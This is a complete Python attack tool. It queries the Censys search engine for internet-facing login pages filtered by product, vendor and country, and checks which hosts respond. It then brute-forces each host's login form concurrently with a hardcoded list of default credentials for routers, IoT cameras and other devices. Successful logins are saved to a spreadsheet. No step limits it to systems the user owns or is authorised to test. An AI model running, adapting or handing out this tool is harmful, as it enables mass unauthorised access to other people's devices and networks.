import censys.search
import requests
import pandas as pd
import paramiko
import threading
from concurrent.futures import ThreadPoolExecutor, as_completed
import urllib3

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)
# Initialize Censys Search API client
def initialize_client():
    try:
        client = censys.search.CensysHosts()
        return client
    except Exception as e:
        print(f"Failed to initialize client: {e}")
        return None

# Query Censys with parameters
def query(client, hostname, pages, label, vendor=None, num=100, ser_name=None, region=None, vulnerability=None):
    # Construct the search query based on available parameters
    search = []
    
    if ser_name:
        search.append(f'services.service_name:{ser_name}')
    
    if region:
        search.append(f'location.country_code:{region}')
    
    if hostname:
        search.append(f'services.software.product:{hostname}')

    if vendor:
        search.append(f'services.software.vendor:{vendor}')
    
    if vulnerability:
        search.append(f'vulnerabilities.cve:{vulnerability}')

    if label:
        search.append(f'labels:{label}')
    
    # Join all conditions with AND if multiple conditions are present
    search_query = ' AND '.join(search)
    print(search_query)

    try:
        all_results = []
        for page in range(1, pages + 1):  # Iterate over each page
            #get one page of results
            page_results = client.search(
                search_query,  
                per_page=num,  
                page=page      
            )
            all_results.extend(page_results)  # Add current page's results to the full list

        return all_results
    except Exception as e:
        print(f"Error during Censys query: {e}")
        return []

#saves alive and vulnerable ips to seperate excel files
def save_to_excel(alive, vulnerable):
    alive_file = "alive_ips.xlsx"
    vulnerable_file = "vulnerable_ips.xlsx"
    
    try:
        # Save alive IPs to Excel
        if alive:
            df_alive = pd.DataFrame({'ip': alive})
            df_alive.to_excel(alive_file, index=False)
            print(f"Alive IPs saved to '{alive_file}'.")
        else:
            print("No alive IPs to save.")

        # Save vulnerable IPs with credentials to Excel
        if vulnerable:
            df_vulnerable = pd.DataFrame(vulnerable)
            df_vulnerable.to_excel(vulnerable_file, index=False)
            print(f"Vulnerable IPs saved to '{vulnerable_file}'.")
        else:
            print("No vulnerable IPs to save.")
    
    except PermissionError as e:
        print(f"Permission denied: {e}")
    except Exception as e:
        print(f"An error occurred while saving to Excel: {e}")

#checks which ips are alive
def check_alive_ips(ips):
    alive_ips = []  # List to store alive IPs
    lock = threading.Lock()  # Lock to manage access to alive_ips list

    def check_ip(ip):
        try:
            response = requests.get(f'http://{ip}', timeout=2)
            if response.status_code == 200:
                print(f"Alive IP: {ip}")
                with lock:  # Lock the section where we append to the list
                    alive_ips.append(ip)  # Append to the alive_ips list
        except requests.RequestException:
            print(f"Dead IP: {ip}")

    threads = []
    for ip in ips:
        thread = threading.Thread(target=check_ip, args=(ip,))
        thread.start()
        threads.append(thread)  # Keep track of threads

    # Wait for all threads to complete
    for thread in threads:
        thread.join()
    
    return alive_ips  

# Brute-force login attempt using a large list of default credentials
def brute_force_login(ips):

    #list of vulnerable ips
    vulnerable = []

    lock = threading.Lock()

    # List of default usernames and passwords
    credentials = [
        # Common default combinations
        ('admin', 'admin'), ('admin', 'password'), ('admin', '1234'), 
        ('admin', '123456'), ('admin', '12345'), ('root', 'root'), 
        ('root', 'password'), ('root', '1234'), ('root', '12345'),
        ('root', '123456'), ('user', 'user'), ('user', 'password'),
        ('user', '1234'), ('user', '12345'), ('guest', 'guest'),
        ('guest', 'password'), ('guest', '1234'), ('guest', '12345'),
        ('test', 'test'), ('test', 'password'), ('test', '1234'),

        # Common vendor/device-specific combinations
        ('cisco', 'cisco'), ('ubnt', 'ubnt'), ('admin', 'ubnt'), 
        ('dlink', 'admin'), ('admin', 'zyxel'), ('admin', 'smcadmin'),
        ('zyxel', 'zyxel'), ('tplink', 'admin'), ('admin', 'tplink'),
        ('huawei', 'admin'), ('huawei', 'root'), ('admin', 'huawei123'),
        ('support', 'support'), ('support', 'password'), ('netgear', 'admin'),
        ('netgear', 'password'), ('admin', 'netgear'), ('ubiquiti', 'ubnt'),
        ('admin', 'ubiquiti'), ('supervisor', 'supervisor'), ('supervisor', 'password'),

        # Manufacturer-specific credentials
        ('default', 'default'), ('administrator', 'administrator'),
        ('admin', 'changeme'), ('root', 'changeme'), ('admin', '123456789'), 
        ('root', '123456789'), ('admin', '111111'), ('admin', '0000'), 
        ('root', '0000'), ('admin', '000000'), ('root', '000000'), 
        ('admin', '1'), ('root', '1'), ('user', '1'), ('guest', '1'),
        ('admin', 'iloveyou'), ('root', 'iloveyou'), ('admin', 'secret'),
        ('root', 'secret'), ('user', 'secret'), ('admin', 'trustno1'),
        
        # Common weak passwords
        ('admin', 'welcome'), ('admin', 'letmein'), ('admin', 'qwerty'),
        ('admin', 'asdfgh'), ('admin', 'pass'), ('admin', 'password123'),
        ('admin', 'password1'), ('user', 'welcome'), ('guest', 'welcome'),
        ('root', 'welcome'), ('admin', 'abc123'), ('root', 'abc123'),
        ('guest', 'abc123'), ('admin', 'master'), ('root', 'master'),
        ('user', 'master'), ('guest', 'master'), ('admin', 'access'),
        ('root', 'access'), ('user', 'access'), ('guest', 'access'),
        
        # Extended weak passwords
        ('admin', 'superuser'), ('root', 'superuser'), ('admin', 'letmein123'),
        ('root', 'letmein123'), ('guest', 'letmein123'), ('user', 'letmein123'),
        ('admin', 'admin1'), ('root', 'admin1'), ('admin', 'admin12'),
        ('admin', 'admin123'), ('root', 'admin123'), ('root', 'adminpass'),
        ('admin', 'adminpass'), ('root', 'root123'), ('root', 'root1234'),
        ('admin', 'pass1234'), ('root', 'pass1234'), ('user', 'pass1234'),
        ('admin', 'supersecure'), ('root', 'supersecure'), ('guest', 'supersecure'),
        
        # Additional vendor-specific credentials
        ('linksys', 'admin'), ('netgear', 'password'), ('zyxel', '1234'),
        ('zyxel', 'admin'), ('zyxel', '12345'), ('ubiquiti', 'ubiquiti'),
        ('dlink', '1234'), ('dlink', '12345'), ('dlink', 'admin123'),
        ('tplink', 'admin123'), ('tplink', 'tplink'), ('smcadmin', 'smcadmin'),
        ('fortinet', 'admin'), ('fortinet', 'password'), ('openwrt', 'openwrt'),
        
        # IoT Devices and other vendor-related credentials
        ('camera', 'admin'), ('camera', 'password'), ('ipcam', 'ipcam'),
        ('admin', 'iotadmin'), ('root', 'iotroot'), ('user', 'iotuser'),
        ('default', 'password'), ('guest', 'guest123'), ('admin', 'default'),
        ('default', 'admin'), ('guest', 'guest1234'), ('iot', 'iot'),
        
        # Extended common credentials
        ('root', '123'), ('admin', '123'), ('user', '123'), ('guest', '123'),
        ('root', 'admin'), ('user', 'admin'), ('root', 'guest'), ('admin', 'guest'),
        ('guest', 'admin'), ('guest', 'root'), ('support', '1234'), ('support', 'admin'),
        ('admin', '1111'), ('root', '1111'), ('guest', '1111'), ('user', '1111'),
        ('admin', 'super'), ('root', 'super'), ('user', 'super'), ('admin', 'system'),
        ('root', 'system'), ('guest', 'system')
    ]

    def brute_force(ip):
        url = f"https://{ip}/login"  # Adjust the login path as necessary
        try:
            for username, password in credentials:
                data = {
                    'username': username,
                    'password': password
                }
                try:
                    # Sending a POST request to the login page
                    response = requests.post(url, data=data, verify=False, timeout=3)

                    # Check if login was successful (status code 200 and no "Login failed" in response)
                    if response.status_code == 200 and "Login failed" not in response.text:
                        print(f"Successful login on {ip} with {username}/{password}")
                        with lock:  # Ensure thread-safe access to the vulnerable list
                            vulnerable.append({'ip': ip, 'username': username, 'password': password})
                        return True  # Stop after the first successful login
                    else:
                        continue  # Try the next credentials
                except requests.exceptions.RequestException as e:
                    # Check for max retries error and stop trying for this IP if it occurs
                    if isinstance(e, requests.exceptions.ConnectionError) and 'Max retries exceeded with url' in str(e):
                        print(f"Max retries exceeded for {ip}, skipping further attempts.")
                        return False  # Stop brute-forcing this IP
                    else:
                        continue  # Ignore other errors and continue trying other credentials

            return False  # No successful login for this IP
        except Exception as e:
            print(f"Error for {ip}: {e}")
            return False

    def worker(ip):
        brute_force(ip)

    # Use ThreadPoolExecutor for concurrent requests
    with ThreadPoolExecutor(max_workers=50) as executor:  # Adjust max_workers based on your system's capacity
        futures = [executor.submit(worker, ip) for ip in ips]

        for future in as_completed(futures):
            try:
                future.result()  # This ensures we capture any potential exceptions
            except Exception as e:
                print(f"An error occurred: {e}")

    return vulnerable

# ask the required details from the user
def take_input():
    # Ask the user for the name of the service
    host_name = input("Enter software product: ")
    if host_name == '':
        host_name = None
    
    vendor = input("Enter software vendor/company (can leave blank): ")
    if vendor == '':
        vendor = None

    service_name = input("Specific service (leave empty if need all): ")
    if service_name == '':
        service_name = None

    # Calculate the number of pages and per-page results needed to meet the user's requirement
    while True:
        try:
            pages = int(input("The number pages you want (per page 100): "))
            if pages > 0:
                break
            else:
                print("Please enter a positive integer.")
        except ValueError:
            print("Please enter a valid input.")

    # Ask the user for the region they want to search in 
    region = input("Enter country code (leave empty for all): ")
    if region == '':
        region = None

    label = input("Add a label, default set to 'login-page' (leave empty if want default or enter 'n' for no label): ")
    if label == '':
        label = 'login-page'
    elif label == 'n':
        label = None

    return host_name, vendor, service_name, pages, region, label

# Basically the main func
def censys_process():
    host_name, vendor, service_name, pages, region, label = take_input()

    client = initialize_client()

    if client:
        # Query for all HTTP servers
        results = query(client, host_name,  pages, label, vendor=vendor, ser_name=service_name, region=region)  # Adjust the number of results as needed

        # If results are empty, notify the user
        if not results:
            print("No results found from the Censys query.")
        ips = []
        for page in results:
            for host in page:
                if 'ip' in host:
                    ips.append(host['ip'])

        ips = list(set(ips))

        alive_ips = check_alive_ips(ips)

        vulnerable = brute_force_login(alive_ips)

        print("Alive IPs: ", alive_ips)
        print("Vulnerable IPs: ", vulnerable)

        if input("Would you like to save the results to excel files? (y/n): ") == 'y':
            save_to_excel(alive_ips, vulnerable)
        input("Press enter to exit")

if __name__ == '__main__':
    censys_process()
